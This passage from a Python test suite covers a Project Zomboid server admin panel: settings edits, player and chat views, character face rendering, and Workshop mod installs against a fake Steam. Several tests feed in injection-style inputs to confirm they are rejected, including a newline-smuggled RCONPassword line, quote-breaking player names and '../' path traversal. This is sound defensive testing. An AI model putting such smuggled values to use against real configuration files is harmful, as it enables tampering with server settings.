                           (f"{media}/scripts/a/items.txt", "module Base {\n item Axe\n {\n  DisplayCategory = ToolWeapon,\n }\n item Axe_Old {\n  DisplayCategory = ToolWeapon,\n }\n item Hole {\n  DisplayCategory = ZedDmg,\n }\n"
                            " item Secret {\n  Hidden = true,\n }\n item NoName {\n }\n /* item Gone {\n } */\n}"),
                           (f"{media}/scripts/cars.txt", "module Base {\n vehicle Van\n {\n  mass = 5,\n }\n vehicle VanSmashedLeft {\n  carModelName = Van,\n }\n vehicle Van_Red {\n  carModelName = Van,\n }\n}"),
                           (f"{mod}/scripts/mine.txt", "module Lamps {\n item Lamp {\n  DisplayName = Good Lamp,\n  DisplayCategory = LightSource,\n }\n}")):
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w") as f:
                f.write(text)
        self.sign_in()
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "things"}), (200, {"items": [["Base.Axe", "Fire Axe", "Tool Weapon"]], "vehicles": [["Base.Van", "Big Van", ""]]}))
        with open(self.ini, "a") as f:
            f.write("\nMods=\\Lamps\n\nWorkshopItems=1000001\n")
        self.assertIn(["Lamps.Lamp", "Good Lamp", "Light Source"], self.ask("/api/zomboid/options", {"op": "things"})[1]["items"])

    def test_the_files_as_text(self):
        self.sign_in()
        game, world = (self.ask("/api/zomboid/options", {"op": "text", "which": which}) for which in ("game", "world"))
        self.assertEqual((game[0], world), (200, (200, {"text": PZ_LUA})))
        self.assertIn("# People can fight\nPVP=true\n", game[1]["text"])
        for hidden in ("secret", "RCON", "DiscordToken", "Nobody but the panel", "A bot"):
            self.assertNotIn(hidden, game[1]["text"])
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "text", "which": "../name"})[0], 400)

    def test_saving_changes_only_those_lines(self):
        self.sign_in()
        self.assertEqual(self.save("game", PVP="false", PublicName='a=b "c" \u00e9')[0], 200)
        self.assertEqual(self.read(self.ini), PZ_INI.replace("PVP=true", "PVP=false").replace('knox = "town"', 'a=b "c" \u00e9'))
        self.assertEqual(self.save("world", Zombies="1", FoodLootNew="2", RemovalList='Base."Axe\\', SomeTable__Thumpers="-1")[0], 200)
        self.assertEqual(self.read(self.lua), PZ_LUA.replace("Zombies = 4", "Zombies = 1").replace("0.6,", "2.0,").replace('"Base.Hat"', '"Base.\\"Axe\\\\"').replace("Thumpers = 25", "Thumpers = -1"))
        world = {item["key"]: item["value"] for item in self.ask("/api/zomboid/options", {"op": "read"})[1]["world"]}
        self.assertEqual(world["RemovalList"], 'Base."Axe\\')
        self.assertEqual(len(os.listdir(f"{self.dir}/pz/panel-files/versions/world")), 1)

    def test_nothing_odd_gets_in(self):
        self.sign_in()
        for which, bad, status in (("game", {"MaxPlayers": "255"}, 400), ("game", {"MaxPlayers": "8.5"}, 400), ("game", {"MaxPlayers": 8}, 400), ("game", {"PVP": "maybe"}, 400),
                                   ("game", {"PublicName": "x\nRCONPassword=y"}, 400), ("game", {"RCONPassword": "x"}, 404), ("game", {"RCONPort": "1"}, 404), ("game", {"New": "x"}, 404),
                                   ("world", {"Zombies": "2"}, 400), ("world", {"RemovalList": "x\n}"}, 400), ("world", {"VERSION": "7"}, 404), ("world", {"FoodLootNew": "nan"}, 400),
                                   ("rcon", {"PVP": "true"}, 400), ("game", {}, 400), ("game", ["PVP"], 400), ("game", {"PVP": "false", "MaxPlayers": "0"}, 400)):
            self.assertEqual(self.ask("/api/zomboid/options", {"op": "save", "which": which, "set": bad})[0], status, bad)
        self.assertEqual((self.read(self.ini), self.read(self.lua)), (PZ_INI, PZ_LUA))
        self.assertNotIn("reloadoptions", self.game.commands)
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "format"})[0], 404)

    def test_what_works_now_and_what_waits(self):
        self.sign_in()
        waiting = lambda: self.ask("/api/state")[1]["unapplied"]  # noqa: E731
        self.save("game", PVP="false")
        self.assertIn("reloadoptions", self.game.commands)
        self.assertEqual(waiting(), [])
        self.save("game", MaxPlayers="20")
        self.save("world", Zombies="1")
        self.save("game", DiscordToken="another")
        self.assertEqual(waiting(), ["game:DiscordToken", "game:MaxPlayers", "world:Zombies"])
        self.assertEqual(self.ask("/api/state")[1]["players"]["max"], 16)  # still what it started with
        self.save("world", Zombies="4")
        self.save("game", MaxPlayers="16")
        self.assertEqual(waiting(), ["game:DiscordToken"])  # the others are back to what the game has
        self.assertNotIn("another", self.read(f"{self.dir}/unapplied.json"))
        self.put("active", "inactive")
        self.game.commands.clear()
        self.save("game", PVP="true")
        self.assertEqual((waiting(), self.game.commands), ([], []))  # it's off, so they go in at the next start

    def test_only_the_owner(self):
        self.sign_in()
        _, code = self.ask("/api/helpers", {"do": "add", "name": "Mod", "role": "moderator"})
        self.cookie = ""
        self.ask("/api/join", {"code": code["code"], "password": "a long password"})
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        for body in ({"op": "read"}, {"op": "save", "which": "game", "set": {"PVP": "false"}}):
            self.assertEqual(self.ask("/api/zomboid/options", body)[0], 403)
        self.assertIsNone(panel.DOOR_POSTS.fullmatch("/api/zomboid/options"))

    def test_a_server_that_never_started(self):
        os.remove(self.lua)
        self.sign_in()
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "read"})[1]["world"], [])
        self.assertEqual(self.save("world", Zombies="1")[0], 409)

    # Its players, its chat and their faces.

    def people(self):
        """Made-up accounts and characters, the way the game keeps them."""
        import sqlite3
        base = f"{self.dir}/pz/data"
        with open(self.ini, "a") as f:
            f.write("\nOpen=false\n")
        for folder in ("db", "Saves/Multiplayer/knox", "Logs/logs_old"):
            os.makedirs(f"{base}/{folder}")
        for path, lines in ((f"{base}/db/knox.db", ["CREATE TABLE role (id INTEGER, name TEXT)", "INSERT INTO role VALUES (1, 'banned'), (2, 'user'), (7, 'admin')",
                             "CREATE TABLE whitelist (username TEXT, role INTEGER)", "INSERT INTO whitelist VALUES ('admin', 7), ('Zo\u00eb', 2), ('Greg', 1), ('Boss Lady', 7)",
                             "CREATE TABLE userlog (id INTEGER, username TEXT, type TEXT, text TEXT)", "INSERT INTO userlog VALUES (1, 'Greg', 'Banned', 'loud')"]),
                            (f"{base}/Saves/Multiplayer/knox/players.db", ["CREATE TABLE networkPlayers (id INTEGER PRIMARY KEY, username TEXT, isDead BOOLEAN, data BLOB)"])):
            with contextlib.closing(sqlite3.connect(path)) as db:
                for line in lines:
                    db.execute(line)
                if "players.db" in path:
                    db.executemany("INSERT INTO networkPlayers (username, isDead, data) VALUES (?, ?, ?)", [("Zo\u00eb", 0, self.character()), ("wan-derer", 1, b"\1\1not like that")])
                db.commit()

    @staticmethod
    def character():
        text = lambda words: struct.pack(">h", len(words)) + words.encode()  # noqa: E731
        return (struct.pack(">bb5fi", 1, 1, 0, 0, 0, 0, 0, 1) + b"\1" + struct.pack(">i", 1) + b"\0" + text("key") + b"\1" + struct.pack(">d", 1) + b"\1" + struct.pack(">i", 1) +
                text("Kate") + text("Smith") + text("x") + struct.pack(">i", 1) + text("nurse") + struct.pack(">ii", 0, 1) + text("Fitness") + struct.pack(">i", 3) +
                text("VoiceFemale") + struct.pack(">fi", 0, 1) + bytes([4 | 64 | 32, 200, 100, 50]) +
                struct.pack(">bbb", 0, 2, 0) + text("FemaleBody03") + text("Bob") + rest_of_character([("Hat_Cap", {"choice": 1}), ("Shirt", {"tint": (10, 200, 30)})], 93.5, 1204))

    def log(self, name, *lines):
        with open(f"{self.dir}/pz/data/Logs/{name}", "a", encoding="utf-8") as f:
            for ago, text in lines:
                f.write(time.strftime("[%d-%m-%y %H:%M:%S.000]", time.localtime(time.time() - ago)) + text + "\n")

    def test_players(self):
        self.people()
        self.sign_in()
        self.assertIn("players", self.ask("/api/state")[1]["can"])
        self.log("a_user.txt", (7200, '[info] 7 "Zo\u00eb" fully connected (1,2,0).'), (3600, " user Zo\u00eb died at (1,2,0) (non pvp)."), (1800, ' 7 "Zo\u00eb" disconnected player (1,2,0).'))
        self.log("a_PerkLog.txt", (1900, "[info] [7][Zo\u00eb][1,2,0][Login][Hours Survived: 93]."))
        found = self.ask("/api/zomboid/files", {"op": "players"})[1]
        people = {one["name"]: one for one in found["players"]}
        self.assertEqual(set(people), {"Zo\u00eb", "Greg", "Boss Lady", "wan-derer"})  # not the game's own account
        self.assertEqual([(people[n]["listed"], people[n]["op"], people[n]["banned"], people[n]["played"]) for n in ("Zo\u00eb", "Greg", "Boss Lady", "wan-derer")],
                         [(True, False, False, True), (True, False, True, False), (True, True, False, False), (False, False, False, True)])
        self.assertEqual((people["Greg"]["reason"], found["whitelist"]), ("loud", True))
        self.assertAlmostEqual(people["Zo\u00eb"]["seen"] / 1000, time.time() - 1800, delta=5)
        status, one = self.ask(f"/api/zomboid/person?player={people['Zo\u00eb']['id']}&name=Zo%C3%AB")
        self.assertEqual((status, one["played"], one["deaths"], one["survived"], one["character"], len(one["visits"])), (200, 5400, 1, 93, True, 1))
        self.assertEqual(one["look"], {"woman": True, "hair_color": [200, 100, 50], "tone": 2, "skin": "FemaleBody03", "hair": "Bob",
                                       "worn": [{"item": "Hat_Cap", "choice": 1}, {"item": "Shirt", "tint": [10, 200, 30]}]})
        self.assertEqual((one["killed"], found["join"]["port"], found["join"]["password"]), (1204, "16261", False))
        self.assertIsNone(self.ask(f"/api/zomboid/person?player={people['wan-derer']['id']}&name=wan-derer")[1]["look"])

    def test_a_log_is_read_again_only_when_it_changed(self):
        with unittest.mock.patch.dict(sys.modules), unittest.mock.patch.dict(os.environ, {"PZ_BASE": f"{self.dir}/pz"}), unittest.mock.patch.object(sys, "path", [f"{ROOT}/app", *sys.path]):
            sys.modules.pop("zomboid", None)
            import zomboid
        os.makedirs(f"{self.dir}/pz/data/Logs", exist_ok=True)
        self.log("a_user.txt", (100, ' 7 "Ann" fully connected (1,2,0).'), (50, ' 7 "Ann" disconnected player (1,2,0).'))
        who = lambda since=0: [(name, what) for _, name, what in zomboid.happened(since)]  # noqa: E731
        self.assertEqual((who(), who()), ([("Ann", "joined"), ("Ann", "left")],) * 2)
        self.assertEqual(who((time.time() - 75) * 1000), [("Ann", "left")])
        self.assertEqual((zomboid.parsed.cache_info().misses, zomboid.parsed.cache_info().hits), (1, 2))
        self.log("a_user.txt", (10, " user Ann died at (1,2,0) (non pvp)."))
        self.assertEqual(who()[-1], ("Ann", "died"))

    def test_a_password_stays_out_of_the_logs(self):
        self.people()
        self.sign_in()
        for typed in ('adduser "Ann B" "hunter2"', "/adduser Ann hunter2", 'ADDUSER "Ann" "hunter2', "setpassword Ann hunter2", 'changepwd "hunter2" "hunter2b"', "changeoption Password hunter2",
                      'changeoption "DiscordToken" "hunter2"', "changeoption RCONPassword hunter2", "changeoption Open true", 'adduser "Cas"'):
            self.assertEqual(self.ask("/api/zomboid/command", {"command": typed})[0], 200, typed)
        self.process.terminate()
        said = self.process.communicate()[1]
        self.launch()
        self.assertNotIn("hunter2", said)
        for kept in ('adduser "Ann B" (password not shown)', "changeoption Open true", "changeoption Password (not shown)", 'typed in the console: adduser "Cas"\n'):
            self.assertIn(kept, said)

    def test_player_actions(self):
        self.people()
        self.sign_in()
        self.game.commands.clear()
        act = lambda do, name=None: self.ask("/api/zomboid/player", {"do": do, "name": name})[0]  # noqa: E731
        self.assertEqual([act(do, "Boss Lady") for do in ("allow", "op", "deop", "kick", "ban", "unban", "disallow")], [200] * 7)
        self.assertEqual(self.game.commands, ['adduser "Boss Lady"', 'setaccesslevel "Boss Lady" admin', 'setaccesslevel "Boss Lady" user', 'kickuser "Boss Lady"', 'banuser "Boss Lady"',
                                              'unbanuser "Boss Lady"', 'removeuserfromwhitelist "Boss Lady"'])
        self.assertEqual(act("disallow", "Zo\u00eb"), 200)
        self.assertEqual(self.game.commands[-2:], ['removeuserfromwhitelist "Zo\u00eb"', 'kickuser "Zo\u00eb"'])  # the one before runs the server, so they stay
        self.game.commands.clear()
        self.assertEqual({act("allow", bad) for bad in ('a" "b', "@a", "x", " a b", "a\nb", "a.b", "a" * 51, None, ["ab"])}, {400})
        self.assertEqual(self.game.commands, [])
        self.assertEqual(act("whitelist-off"), 200)
        self.assertIn("Open=true", self.read(self.ini))
        self.assertFalse(self.ask("/api/zomboid/files", {"op": "players"})[1]["whitelist"])
        self.assertEqual(self.ask("/api/zomboid/files", {"op": "read", "path": "x"})[0], 404)

    def test_chat(self):
        self.people()
        self.log("logs_old/a_chat.txt", (90, "[info] Got message:ChatMessage{chat=General, author='Zo\u00eb', text='it's quiet'}."))
        self.log("b_chat.txt", *[(60, f"[info] Got message:ChatMessage{{chat={kind}, author='Greg', text='secret'}}.") for kind in ("Private", "Faction", "Safehouse", "Admin chat", "Radio", "Server")])
        self.log("b_user.txt", (50, '[info] 7 "Boss Lady" fully connected (1,2,0).'))
        self.sign_in()
        state = self.ask("/api/state")[1]
        said = [line for line in state["chat"] + state["log"]["lines"] if line.get("chat")]
        self.assertEqual([(line["chat"]["who"], line["chat"]["text"]) for line in said if line["chat"]["text"] in ("it's quiet", "Boss Lady joined the game")], [("Zo\u00eb", "it's quiet"), ("", "Boss Lady joined the game")])
        self.assertNotIn("secret", json.dumps(state))
        self.log("b_chat.txt", (-2, "[info] Got message:ChatMessage{chat=Local, author='Greg', text='hello'}."))
        more = self.ask("/api/state?server=zomboid&cursor=" + quote(state["log"]["cursor"]))[1]
        self.assertIn("hello", json.dumps(more["log"]["lines"]))
        found = lambda words: [(line["chat"]["who"], line["chat"]["text"]) for line in self.ask("/api/zomboid/search?in=chat&q=" + words)[1]["lines"]]  # noqa: E731
        self.assertEqual((found("QUIET"), found("boss"), found("secret")), ([("Zo\u00eb", "it's quiet")], [("", "Boss Lady joined the game")], []))

    def test_faces(self):
        self.people()
        media, same = f"{self.dir}/pz/server/media", "1,0,0,0,0,1,0,0,0,0,1,0,0,0,0,1"
        shape = lambda left, right, low, top: "template Mesh {\n}\nFrame Bip01_Head {\n FrameTransformMatrix {\n " + same + ";;\n }\n Mesh Body {\n 4;\n " + \
            f"{left};{low};0.0;,\n {right};{low};0.0;,\n {right};{top};0.0;,\n {left};{top};0.0;;\n 1;\n 4;0,1,2,3;;\n" + \
            " MeshNormals {\n 1;\n 0.0;0.0;-1.0;;\n 1;\n 4;0,0,0,0;;\n }\n MeshTextureCoords {\n 4;\n 0.0;1.0;,\n 1.0;1.0;,\n 1.0;0.0;,\n 0.0;0.0;;\n }\n" + \
            " SkinWeights {\n \"Bip01_Head\";\n 4;\n 0,1,2,3;\n 1.0,1.0,1.0,1.0;\n " + same + ";;\n }\n }\n}\n"  # noqa: E731
        for path, text in (("models_X/Skinned/FemaleBody.x", shape(-1.0, 1.0, 0.0, 2.0)), ("models_X/Skinned/Hair/F_Hair_Bob.x", shape(-1.0, 1.0, 0.0, 2.0)),
                           ("models_X/Static/Clothes/F_Cap.x", shape(-1.0, 1.0, 1.8, 2.4)), ("anims_X/Bob/Bob_Idle.x", "AnimationSet Idle {\n}\n"),
                           ("hairStyles/hairStyles.xml", "<female><name>Bob</name><model>skinned\\hair\\f_hair_bob</model><texture>F_Hair_White</texture></female>"), ("hairStyles/beardStyles.xml", ""),
                           ("clothing/clothingItems/Hat_Cap.xml", "<m_FemaleModel>static\\clothes\\f_cap</m_FemaleModel><m_AttachBone>Bip01_Head</m_AttachBone><m_HatCategory>nohair</m_HatCategory>"
                                                                  "<textureChoices>clothes\\hat\\Red</textureChoices><textureChoices>clothes\\hat\\Blue</textureChoices>"),
                           ("clothing/clothingItems/Shirt.xml", "<m_BaseTextures>clothes\\Shirt</m_BaseTextures>"),
                           ("clothing/clothingItems/Strange.xml", "<textureChoices>../../x</textureChoices><textureChoices>bodydmg\\wound</textureChoices>")):
            os.makedirs(os.path.dirname(f"{media}/{path}"), exist_ok=True)
            with open(f"{media}/{path}", "w") as f:
                f.write(text)
        self.sign_in()
        look = lambda: self.ask("/api/zomboid/files", {"op": "players"})[1]  # noqa: E731
        zoe = next(one["id"] for one in look()["players"] if one["name"] == "Zo\u00eb")
        face = f"/api/zomboid/skin?player={zoe}"

        def drawn(path):
            request = urllib.request.Request(f"http://127.0.0.1:{self.port}{path}", headers={"Cookie": self.cookie})
            with urllib.request.urlopen(request) as reply:
                return faces.read_png(reply.read())
        self.assertEqual(self.ask(face)[0], 404)  # no pictures yet
        self.assertEqual(look()["pictures"], {"faces": False, "clothes": False})
        wanted = self.ask("/api/zomboid/options", {"op": "wanted"})[1]
        self.assertLess({"clothes/hat/red", "clothes/hat/blue", "clothes/shirt", "body/masks/chest", "F_Hair_White", "FemaleBody03"}, set(wanted["pictures"]))
        self.assertFalse([name for name in wanted["pictures"] if ".." in name or "wound" in name])
        plain = lambda *color: base64.b64encode(faces.write_png(8, 8, bytes((*color, 255)) * 64)).decode()  # noqa: E731
        add = lambda pictures, last=False: self.ask("/api/zomboid/options", {"op": "pictures", "pictures": pictures, "last": last})[0]  # noqa: E731
        skin = plain(200, 150, 120)
        self.assertEqual({add(bad) for bad in ({"../name": skin}, {"Cow": skin}, {"F_Hair_White": "bm90IG9uZQ=="}, {"F_Hair_White": None}, {"F_Hair_White": skin[:60]}, ["F_Hair_White"], None)}, {400})
        self.assertEqual(add({name: skin for name in wanted["needed"]}), 200)
        self.assertEqual(look()["pictures"], {"faces": True, "clothes": False})
        bare = drawn(face)
        self.assertEqual(bare[:2], faces.FACE)
        self.assertEqual(add({"clothes/hat/red": plain(255, 0, 0), "clothes/hat/blue": plain(0, 0, 255), "clothes/shirt": plain(255, 255, 255)}, True), 200)
        self.assertEqual(look()["pictures"], {"faces": True, "clothes": True})
        whole = drawn(face + "&whole=1")
        self.assertEqual(whole[:2], faces.WHOLE)
        for wide, high, pixels in (whole, drawn(face), drawn(face + "&turned=1")):
            seen = {tuple(pixels[at:at + 3]) for at in range(0, len(pixels), 4) if pixels[at + 3] == 255}
            self.assertTrue(any(blue > 60 and not red and not green for red, green, blue in seen))  # the second cap of the two
            self.assertTrue(any(green > 60 and not red * 2 > green for red, green, blue in seen))  # the shirt, in its own color
            self.assertFalse(any(red > 60 and not green and not blue for red, green, blue in seen))
        self.assertEqual(len(os.listdir(f"{self.dir}/pz/panel-files/faces")), 4)

    def test_stubble(self):
        """It's kept with the wounds, and printed on the skin."""
        start = self.character()
        look = zomboid.look_of(start[:start.index(b"\0\3Bob") + 5] + rest_of_character([("Shirt", {})], 5, 6, ["Wound_Neck", "M_Beard_Stubble"]))
        self.assertEqual((look["stubble"], look["worn"], look["killed"]), (["M_Beard_Stubble"], [{"item": "Shirt"}], 6))

    def test_a_save_that_changed(self):
        """After an update of the game the last part may be somewhere else. The face is still right then."""
        whole = self.character()
        self.assertEqual((zomboid.look_of(whole)["killed"], zomboid.look_of(whole)["hours"]), (1204, 93))
        for end in range(len(whole)):
            look = zomboid.look_of(whole[:end])
            self.assertTrue(look is None or look["hair"] == "Bob")
        self.assertNotIn("worn", zomboid.look_of(whole.replace(b"base:hat", b"base-hat")))
        self.assertNotIn("worn", zomboid.look_of(whole.replace(b"base:hat\0\3", b"base:hat\0\x63")))

    def test_pictures_of_every_kind(self):
        def png(color, step, way=0, more=b""):
            chunk = lambda kind, data: struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))  # noqa: E731
            rows = b"".join(bytes([way]) + bytes([5 * (n + 1) for n in range(step)]) + bytes(step) for _ in range(2))
            return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 2, 2, 8, color, 0, 0, 0)) + more + chunk(b"IDAT", zlib.compress(rows))
        self.assertEqual(faces.read_png(png(6, 4, 1))[2], bytes((5, 10, 15, 20)) * 4)
        self.assertEqual(faces.read_png(png(2, 3, 2))[2], bytes((5, 10, 15, 255, 0, 0, 0, 255, 10, 20, 30, 255, 0, 0, 0, 255)))
        self.assertEqual(faces.read_png(png(0, 1))[2][:4], bytes((5, 5, 5, 255)))
        # Some have few colors: two or four dots in one byte.
        chunk = lambda kind, data: struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))  # noqa: E731
        for depth, row in ((1, 0b01000000), (2, 0b00010000), (4, 0b00000001)):
            small = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 2, 1, depth, 3, 0, 0, 0)) + chunk(b"PLTE", bytes((1, 2, 3, 4, 5, 6))) + chunk(b"IDAT", zlib.compress(bytes((0, row))))
            self.assertEqual(faces.read_png(small)[2], bytes((1, 2, 3, 255, 4, 5, 6, 255)))
        for bad in (b"", b"GIF89a", png(6, 4)[:-20], png(3, 1), png(6, 3)):
            self.assertRaises(ValueError, faces.read_png, bad)

    def test_restarts_can_be_planned(self):
        self.sign_in()
        self.assertEqual(self.ask("/api/zomboid/schedule", {"on": True, "day": 0, "hour": 5})[1], {"restarts_at": {"day": 0, "hour": 5}})


for _name in ("launch", "stop", "put", "calls", "ask", "sign_in"):
    setattr(ZomboidSettingsTest, _name, getattr(PanelTest, _name))


# Puts what's in "library" where Steam would, and writes Steam's list of it. Says no once if there's a file called "busy".
FAKE_STEAMCMD = r"""#!/bin/bash
D="$(dirname "$0")"; echo "$*" >> "$D/steamed"; into="$2"
case "$*" in
  *+app_info_print*) printf '"branches"\n{\n "public"\n {\n  "buildid" "%s"\n  "timeupdated" "1700000000"\n }\n}\n' "$(cat "$D/newest")";;
  *+app_update*) [ -e "$D/busy" ] && { rm "$D/busy"; echo "ERROR! Timeout"; exit 0; }
    echo " Update state (0x61) downloading, progress: 50.00 (5 / 10)"; mkdir -p "$into/steamapps"; echo "\"AppState\" { \"buildid\" \"$(cat "$D/newest")\" }" > "$into/steamapps/appmanifest_380870.acf"
    echo new > "$into/version"; echo "Success! App '380870' fully installed.";;
  *+workshop_download_item*) [ -e "$D/busy" ] && { rm "$D/busy"; echo "ERROR! Download item failed"; exit 0; }
    item="$7"; to="$into/steamapps/workshop"; mkdir -p "$to/content/108600"; rm -rf "$to/content/108600/$item"; cp -r "$D/library/$item" "$to/content/108600/$item"
    python3 -I - "$to" "$item" "$(cat "$D/library/$item/updated")" <<'END'
import re, sys
to, item, when = sys.argv[1:]
path = to + "/appworkshop_108600.acf"
try: known = dict(re.findall(r'"(\d+)"\s*\{\s*"size" "10"\s*"timeupdated" "(\d+)"', open(path).read()))
except OSError: known = {}
known[item] = when
part = "".join('"%s" { "size" "10" "timeupdated" "%s" }\n' % one for one in known.items())
open(path, "w").write('"AppWorkshop"\n{\n"appid" "108600"\n"WorkshopItemsInstalled"\n{\n%s}\n"WorkshopItemDetails"\n{\n%s}\n}\n' % (part, part))
END
    echo "Success. Downloaded item $item to \"$to\" (10 bytes)";;
esac
"""


class FakeSteam:
    """What the Workshop answers, for the mods in "items"."""

    def __init__(self):
        self.items, self.lists, self.needs, self.asked = {}, {}, {}, []
        fake = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def reply(self, data, kind="application/json"):
                self.send_response(200)
                self.send_header("Content-Type", kind)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_POST(self):
                form = urllib.parse.parse_qs(self.rfile.read(int(self.headers["Content-Length"])).decode())
                fake.asked.append(self.path)
                ids = [form[k][0] for k in sorted(form) if k.startswith("publishedfileids")]
                if "GetCollectionDetails" in self.path:
                    found = {"collectiondetails": [{"publishedfileid": i, "result": 1 if i in fake.lists else 9, "children": [{"publishedfileid": c, "filetype": 0} for c in fake.lists.get(i, [])]} for i in ids]}
                else:
                    found = {"publishedfiledetails": [{"publishedfileid": i, "result": 9} if i not in fake.items else
                                                      {"publishedfileid": i, "result": 1, "consumer_app_id": 108600, "creator_app_id": 108600, "file_size": 10, "time_updated": 1000, "tags": [{"tag": "Build 42"}],
                                                       "preview_url": f"http://127.0.0.1:{fake.port}/ugc/{i}/", **fake.items[i]} for i in ids]}
                self.reply(json.dumps({"response": found}).encode())

            def do_GET(self):
                fake.asked.append(self.path)
                if self.path.startswith("/ugc/"):
                    return self.reply(b"\x89PNG small", "image/png")
                ident = self.path.split("id=")[1]
                needs = "".join(f'<a href="https://steamcommunity.com/workshop/filedetails/?id={i}" target="_blank">x</a>' for i in fake.needs.get(ident, []))
                self.reply(f'<div class="requiredItemsContainer" id="RequiredItems">{needs}</div>\n</div>\n</div>'.encode(), "text/html")

            def log_message(self, *args):
                pass
        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()


class ZomboidModsTest(unittest.TestCase):
    """The add-ons page of a Zomboid server: the real panel, zomboid.py and workshop.py, with a made-up Steam."""
    more_env = {}
    LAMP, TOWN, BASE, BAD, OLD = "1000001", "1000002", "1000003", "1000004", "1000005"

    def settings(self, config):
        ZomboidTest.settings(self, config)
        config["servers"][0].update(options_socket=os.path.join(self.dir, "zomboid.sock"), workshop_socket=os.path.join(self.dir, "workshop.sock"), mods_seconds=20)

    def setUp(self):
        PanelTest.setUp(self)
        self.game.online = 0
        base, self.steam = f"{self.dir}/pz", FakeSteam()
        self.addCleanup(self.steam.server.server_close)
        self.addCleanup(self.steam.server.shutdown)
        self.base, self.ini, self.content = base, f"{base}/data/Server/knox.ini", f"{base}/server/steamapps/workshop/content/108600"
        for folder in ("data/Server", "data/Saves/Multiplayer/knox", "server/media/maps/Muldraugh, KY", "server/steamapps", "steam"):
            os.makedirs(f"{base}/{folder}")
        for path, text in (("name", "knox\n"), ("data/Server/knox.ini", PZ_INI + "\nMods=\n\nMap=Muldraugh, KY\n\nWorkshopItems=\n"), ("data/server-console.txt", "LOG  : General > version=42.23.0 abc demo=false\n"),
                           ("data/Saves/Multiplayer/knox/map.bin", "world"), ("server/start-server.sh", ""), ("server/version", "old"), ("server/steamapps/appmanifest_380870.acf", '"AppState" { "buildid" "100" }')):
            with open(f"{base}/{path}", "w") as f:
                f.write(text)
        self.put("newest", "100")
        self.publish(self.LAMP, "Better Lamps", {"42/mod.info": "name=Better Lamps\nid=Lamps\nmodversion=1.2\n"})
        self.publish(self.TOWN, "Oak Town", {"42/mod.info": "name=Oak Town\nid=OakTown\nrequire=\\Tools\n", "common/media/maps/Oak/map.info": "title=Oak\n", "common/media/maps/Oak/10_10.lotheader": ""}, tags=[{"tag": "Build 42"}, {"tag": "Map"}])
        self.publish(self.BASE, "Tools", {"42.10/mod.info": "name=Tools\nid=Tools\n", "42.99/mod.info": "name=Later\nid=Later\n"})
        self.publish(self.BAD, "Bad One", {"42/mod.info": "name=Bad One\nid=Bad\n"})
        self.publish(self.OLD, "Old One", {"mod.info": "name=Old One\nid=Old\n"}, tags=[{"tag": "Build 41"}])
        # A server that starts, unless the bad mod is on. Then it says so, and hangs.
        self.put("hook", f"""#!/bin/bash
case "$*" in *"stop minecraft.service"*) echo inactive > "$FAKE/active";; *"start minecraft.service"*)
  echo active > "$FAKE/active"; : > "$FAKE/said"
  cat {base}/server/version >> "$FAKE/versions"
  if grep -q '^Mods=.*Bad' {self.ini}; then echo spoiled > "{base}/data/Saves/Multiplayer/knox/map.bin"
    printf 'java.lang.RuntimeException: Tag has no items: lamp at zombie.Foo(Foo.java:1).\\n> Server Terminated.\\n' > "$FAKE/said"; fi;; esac
""")
        self.put("journalctl", '#!/bin/bash\ncase "$*" in *--since=*) cat "$FAKE/said" 2>/dev/null;; *) cat "$FAKE/journal";; esac\n')
        self.put("steamcmd", FAKE_STEAMCMD)
        for name in ("hook", "steamcmd"):
            os.chmod(f"{self.dir}/{name}", 0o755)
        here = f"http://127.0.0.1:{self.steam.port}"
        for name in ("zomboid", "workshop"):
            helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/{name}.py"], stdout=subprocess.PIPE, text=True,
                                      env={"PZ_BASE": base, "ZOMBOID_SOCKET": f"{self.dir}/zomboid.sock", "WORKSHOP_SOCKET": f"{self.dir}/workshop.sock", "STEAM_API": here, "STEAM_COMMUNITY": here,
                                           "STEAM_IMAGES": here, "STEAMCMD": f"{self.dir}/steamcmd", "STEAM_PAUSE": "0", "STEAM_SPARE": "0"})
            self.addCleanup(lambda helper=helper: (helper.kill(), helper.communicate()))
            self.assertEqual(helper.stdout.readline(), "ready\n")
        self.sign_in()

    def publish(self, item, name, files, when=1000, **more):
        """Put a mod on the made-up Workshop, or a new version of it."""
        folder = f"{self.dir}/library/{item}"
        shutil.rmtree(folder, ignore_errors=True)
        for path, text in files.items():
            os.makedirs(os.path.dirname(f"{folder}/mods/it/{path}"), exist_ok=True)
            with open(f"{folder}/mods/it/{path}", "w") as f:
                f.write(text)
        with open(f"{folder}/updated", "w") as f:
            f.write(str(when))
        self.steam.items[item] = {"title": name, "time_updated": when, **more}

    def lines(self):
        with open(self.ini) as f:
            said = dict(line.split("=", 1) for line in f.read().splitlines() if "=" in line and line[0] != "#")
        return said["WorkshopItems"], said["Mods"], said["Map"]

    def read(self, path):
        with open(f"{self.base}/{path}") as f:
            return f.read().strip()

    def page(self):
        return self.ask("/api/zomboid/files", {"op": "extras"})[1]

    def do(self, **what):
        return self.ask("/api/zomboid/files", {"op": "change", **what} if "op" not in what else what)

    def update(self, **what):
        return self.ask("/api/zomboid/updates", what)

    def finish(self, status=200):
        """Wait for the job. Gives what it said."""
        self.assertEqual(status if isinstance(status, int) else status[0], 200, status)
        for _ in range(600):
            job = self.ask("/api/state")[1]["job"]
            if job and job["step"] in ("ready", "done", "failed"):
                return job.get("error") or job.get("done") or "ready"
            time.sleep(.05)
        self.fail("it never finished")

    def test_a_missing_mod_keeps_the_window_open(self):
        self.add(self.LAMP)
        self.assertIn("back online", self.apply())
        self.assertFalse(self.ask("/api/state")[1]["job"]["look"])
        with open(f"{self.dir}/hook", "a") as f:
